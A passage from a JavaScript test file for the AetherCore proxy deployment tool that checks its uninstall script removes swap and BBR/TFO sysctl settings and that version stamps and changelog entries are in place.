  'CLI subscription output must say Clash Meta / Mihomo');
// §62 (v20.17): del also removes deploy-time swap and BBR/TFO sysctl
// leftovers. Every step is best-effort so uninstall cannot abort
// midway; runtime congestion-control/qdisc values revert on reboot.
const v217Cli = fs.readFileSync(path.join(ROOT, 'server/aether-cli.sh'), 'utf8');
const v217Del = v217Cli.slice(v217Cli.indexOf('del|uninstall)'), v217Cli.indexOf('[OK] AetherCore 已完整卸载'));
for (const frag of [
  'swapoff /swapfile 2>/dev/null || true',
  'rm -f /swapfile 2>/dev/null || true',
  "sed -i '\\#^/swapfile[[:space:]]#d' /etc/fstab 2>/dev/null || true",
  'sysctl -w vm.swappiness=60 >/dev/null 2>&1 || true',
  "sed -i '/net.core.default_qdisc/d; /net.ipv4.tcp_congestion_control/d; /net.ipv4.tcp_fastopen/d; /net.core.rmem_max/d; /net.core.wmem_max/d' /etc/sysctl.conf 2>/dev/null || true",
  'sysctl -p >/dev/null 2>&1 || true'
]) {
  assert.ok(v217Del.includes(frag), `del swap/sysctl cleanup must run: ${frag}`);
}
assert.ok(v217Del.includes('Runtime congestion-control and')
  && v217Del.includes('qdisc values are not forced here and revert on reboot'),
  'del must document that runtime congestion-control/qdisc values revert on reboot');
assert.ok(v217Del.includes('Pre-AetherCore sysctl values were')
  && v217Del.includes('overwritten at deploy time and are not restored'),
  'del must document that pre-AetherCore sysctl values are not restored');
if (BASH) {
  const chk = spawnSync(BASH.cmd, BASH.args, { input: v217Cli, encoding: 'utf8' });
  assert.equal(chk.status, 0, `aether-cli.sh: bash -n failed: ${chk.stderr}`);
}
// Bookkeeping: stamp and changelog.
assert.ok(v209Index.includes('?v=1.5.37'), 'wizard cache stamp must be ?v=1.5.37');
assert.ok(!v209Index.includes('?v=1.5.36'), 'no stale ?v=1.5.36 reference may remain');
assert.ok(v203Unreleased.includes('aether del 补清 Swap 与 BBR/TFO sysctl 残留 (v20.17)'), 'Unreleased section must record the v20.17 del-cleanup item');
assert.ok(v203Unreleased.includes('三处小边角：Socks5 回环导出、AC_SUB 强校验、Mihomo 文案补齐 (v20.16)'), 'Unreleased section must record the v20.16 edge-fixes item');
assert.ok(v203Unreleased.includes('归档恢复续签补全：先把 .conf.removed 挪回来 (v20.15)'), 'Unreleased section must record the v20.15 conf-restore item');
assert.ok(v203Unreleased.includes('证书三处缺口：--remove 去闸门、归档恢复重注册续签、异域名走归档 (v20.14)'), 'Unreleased section must record the v20.14 cert-gaps item');
assert.ok(v203Unreleased.includes('反向导入三道闸门，别人的指令导不进来 (v20.13)'), 'Unreleased section must record the v20.13 import-gates item');
assert.ok(v203Unreleased.includes('Socks5 留着但加防呆护栏 (v20.13)'), 'Unreleased section must record the v20.13 socks5 item');
assert.ok(v203Unreleased.includes('切自签/手动证书时停掉 acme.sh 续签 (v20.13)'), 'Unreleased section must record the v20.13 acme-remove item');
assert.ok(v203Unreleased.includes('场景预设可取消、Naive 提示改字 (v20.13)'), 'Unreleased section must record the v20.13 UI follow-up item');
console.log('AETHERCORE ALL TESTS PASSED (vx+ax upgrades, zero-emoji UI, 18 protocols, 11 WARP apps, ML-KEM-768, sslip.io, SPDX)');
